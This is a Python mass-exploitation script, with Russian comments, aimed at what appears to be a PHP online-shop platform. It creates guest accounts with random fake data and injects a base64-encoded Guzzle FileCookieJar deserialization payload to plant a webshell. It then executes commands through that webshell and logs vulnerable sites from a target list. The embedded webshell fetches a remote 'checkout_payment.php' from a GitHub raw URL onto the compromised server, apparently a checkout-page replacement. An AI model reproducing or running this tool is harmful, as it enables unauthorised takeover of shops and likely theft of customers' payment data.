import sys, requests, base64, random, string, threading, datetime
from bs4 import BeautifulSoup
from queue import Queue
import os
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

input_file = "C:\\Users\\BOMBARDIRO KROKODILO\\Desktop\\Targets\\77777.txt"
output_file = "C:\\Users\\BOMBARDIRO KROKODILO\\Desktop\\Targets\\66666.txt"
threads = 5

lock = threading.Lock()

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 13_2_1) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/113.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36",
]

def randstr(n=12):
    return ''.join(random.choices(string.ascii_letters, k=n))

def randmail():
    return randstr(7) + "." + randstr(5) + "@" + randstr(4) + ".com"

def random_dob(min_age=21, max_age=48):
    today = datetime.date.today()
    start_year = today.year - max_age
    end_year = today.year - min_age
    year = random.randint(start_year, end_year)
    month = random.randint(1, 12)
    day = random.randint(1, [31, 29 if year%4==0 else 28, 31,30,31,30,31,31,30,31,30,31][month-1])
    dob = datetime.date(year, month, day)
    return dob.strftime("%d.%m.%Y"), int(datetime.datetime(year, month, day).timestamp() * 1000)

def exploit(base_url, shell_name=None, shell_param=None, cmd='id', session=None):
    try:
        s = session or requests.Session()
        s.verify = False
        s.headers.update({
            "User-Agent": random.choice(USER_AGENTS),
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
            "Accept-Language": "en-US,en;q=0.9",
            "Connection": "keep-alive"
        })

        # Получаем корень домена
        parsed = requests.utils.urlparse(base_url)
        root_url = f"{parsed.scheme}://{parsed.netloc}"
        host = parsed.netloc

        # Step 1: CreateGuest - get country, CSRF, state
        try:
            r = s.get(f"{root_url}/shop.php?do=CreateGuest", timeout=30, allow_redirects=True)
        except Exception as e:
            print(f"[-] [{base_url}] CreateGuest connect error: {e}")
            return

        if r.status_code != 200:
            print(f"[-] [{base_url}] CreateGuest HTTP {r.status_code}")
            return

        soup = BeautifulSoup(r.text, 'html.parser')

        # ---- улучшенный и чистый парсер country ----
        country = None

        # 1) <select id="country"> или <select name="country">
        sel = (
            soup.find("select", attrs={"id": "country"}) or
            soup.find("select", attrs={"name": "country"})
        )

        if sel:
            opt = sel.find("option", selected=True) or sel.find("option")
            if opt:
                val = opt.get("value") or opt.text.strip()
                if val:
                    country = val

        # 2) hidden input <input name="country" value="DE">
        if not country:
            hidden = soup.find("input", attrs={"name": "country"})
            if hidden and hidden.get("value"):
                country = hidden.get("value").strip()

        # 3) fallback — если встречается слово "Deutschland"
        if not country:
            txt = soup.get_text(" ", strip=True).lower()
            if "deutschland" in txt:
                country = "DE"

        # 4) если после всех попыток country все ещё нет → выход
        if not country:
            print(f"[-] [{base_url}] Не удалось получить country code.")
            return

        # ---- csrf ----
        csrf = None
        for inp in soup.find_all('input', {'type': 'hidden'}):
            name = (inp.get('name') or '').lower()
            if 'csrf' in name or 'token' in name:
                csrf = inp.get('value')
                break

        # ---- state / selected_zone_id ----
        state = None
        selected_zone_id = None

        sel_state = (
            soup.find('select', id='state') or
            soup.find('select', attrs={'name': 'state'})
        )
        if sel_state:
            options = [
                o for o in sel_state.find_all('option')
                if o.get('value') and o.get('value').isdigit()
            ]
            if options:
                # чтобы не менять поведение на каждом запросе — не random
                opt = options[0]
                state = opt.get('value')
                selected_zone_id = state

        firstname, lastname = randstr(6), randstr(8)
        email = randmail()
        dob_str, ts_dob = random_dob()

        data = {
            "salutation": "mr",
            "firstname": firstname,
            "lastname": lastname,
            "email_address": email,
            "email_address_confirm": email,
            "street_address": randstr(10),
            "house_number": str(random.randint(1, 99)),
            "postcode": ''.join(random.choices(string.digits, k=5)),
            "city": randstr(7),
            "country": country,
            "telephone": ''.join(random.choices(string.digits, k=10)),
            "fax": "",
            "b2b_status": "0",
            "company": "",
            "vat": "",
            "privacy_accepted": "1",
            "action": "process",
            "dob": dob_str,
            "ts_dob": ts_dob,
            "date_of_birth": dob_str,
        }
        if state:
            data["state"] = state
            data["selected_zone_id"] = selected_zone_id
        if csrf:
            # имя поля может отличаться, на своём сайте лучше подсмотреть реальное name=
            data['csrf_token'] = csrf

        s.headers['Referer'] = f"{root_url}/shop.php?do=CreateGuest"

        r = s.post(f"{root_url}/shop.php?do=CreateGuest/Proceed",
                   data=data, allow_redirects=False, timeout=30)
        if r.status_code not in [302, 303]:
            print(f"[-] [{root_url}] CreateGuest/Proceed вернул {r.status_code}")
            return

        shell_name = shell_name or randstr(10) + ".php"
        shell_param = shell_param or randstr(8)
        webshell_code = "<?php eval(base64_decode('ZmlsZV9wdXRfY29udGVudHMoJ2NoZWNrb3V0X3BheW1lbnQucGhwJywgZmlsZV9nZXRfY29udGVudHMoJ2h0dHBzOi8vcmF3LmdpdGh1YnVzZXJjb250ZW50LmNvbS9yaWNoYmlnYm9ubnkxODgtdGVjaC9iYWViYmVuL3JlZnMvaGVhZHMvbWFpbi9jaGVja291dF9wYXltZW50LnBocCcpKTs=')); ?>"
        payload = (
            f'O:31:"GuzzleHttp\\Cookie\\FileCookieJar":4:{{s:36:"\x00GuzzleHttp\\Cookie\\CookieJar\x00cookies";a:1:{{'
            f'i:0;O:27:"GuzzleHttp\\Cookie\\SetCookie":1:{{s:33:"\x00GuzzleHttp\\Cookie\\SetCookie\x00data";a:9:{{'
            f's:7:"Expires";i:1;s:7:"Discard";b:0;s:5:"Value";s:{len(webshell_code)}:"{webshell_code}";'
            f's:4:"Path";s:1:"/";s:4:"Name";s:{len(randstr(8))}:"{randstr(8)}";'
            f's:6:"Domain";s:{len(host)}:"{host}";'
            f's:6:"Secure";b:0;s:8:"Httponly";b:0;s:7:"Max-Age";i:3;}}}}}}'
            f's:39:"\x00GuzzleHttp\\Cookie\\CookieJar\x00strictMode";N;'
            f's:41:"\x00GuzzleHttp\\Cookie\\FileCookieJar\x00filename";s:{len(shell_name)}:"{shell_name}";'
            f's:52:"\x00GuzzleHttp\\Cookie\\FileCookieJar\x00storeSessionCookies";b:1;}}'
        )
        payload_b64 = base64.b64encode(payload.encode()).decode()

        addr_data = {
            "checkout_started": "0",
            "search": payload_b64,
            "street_address": randstr(8),
            "house_number": str(random.randint(1, 99)),
            "additional_info": "",
            "postcode": ''.join(random.choices(string.digits, k=5)),
            "city": randstr(6),
            "country": "DE",
            "firstname": firstname,
            "lastname": lastname,
            "postnumber": ''.join(random.choices(string.digits, k=6)),
            "psf_name": randstr(2)
        }
        s.headers['Referer'] = f"{root_url}/shop.php?do=Checkout&step=shipping"
        r = s.post(f"{base_url}/shop.php?do=Parcelshopfinder/AddAddressBookEntry", data=addr_data, timeout=25)
        if r.status_code not in [200, 500]:
            print(f"[-] [{root_url}] Не удалось отправить payload ({r.status_code})")
            return

        b64cmd = base64.b64encode(cmd.encode()).decode()
        r = s.post(f"{root_url}/{shell_name}", data={shell_param: f"eval(base64_decode('{b64cmd}'));"}, timeout=25)
        resp = r.text.strip()

        print(f"[+] [{base_url}] Ответ от шелла: {resp[:60]}...")
        if "Expires" in resp and "Discard" in resp and host in resp:
            with lock:
                with open(output_file, "a", encoding="utf-8") as f:
                    f.write(root_url + "\n")
            print(f"[!!!] УЯЗВИМ: {root_url}/{shell_name}")

    except Exception as e:
        print(f"[!] Ошибка на {root_url}: {e}")

def worker(q):
    while not q.empty():
        url = q.get()
        exploit(url.strip())
        q.task_done()

def main():
    if not os.path.exists(input_file):
        print(f"[!] Нет входного файла: {input_file}")
        return

    with open(input_file, "r", encoding="utf-8") as f:
        targets = [line.strip() for line in f if line.strip()]

    q = Queue()
    for target in targets:
        q.put(target)

    print(f"[i] Всего целей: {q.qsize()} | Запуск {threads} потоков")

    for _ in range(threads):
        t = threading.Thread(target=worker, args=(q,), daemon=True)
        t.start()

    q.join()
    print("[✓] Завершено")

if __name__ == "__main__":
    main()
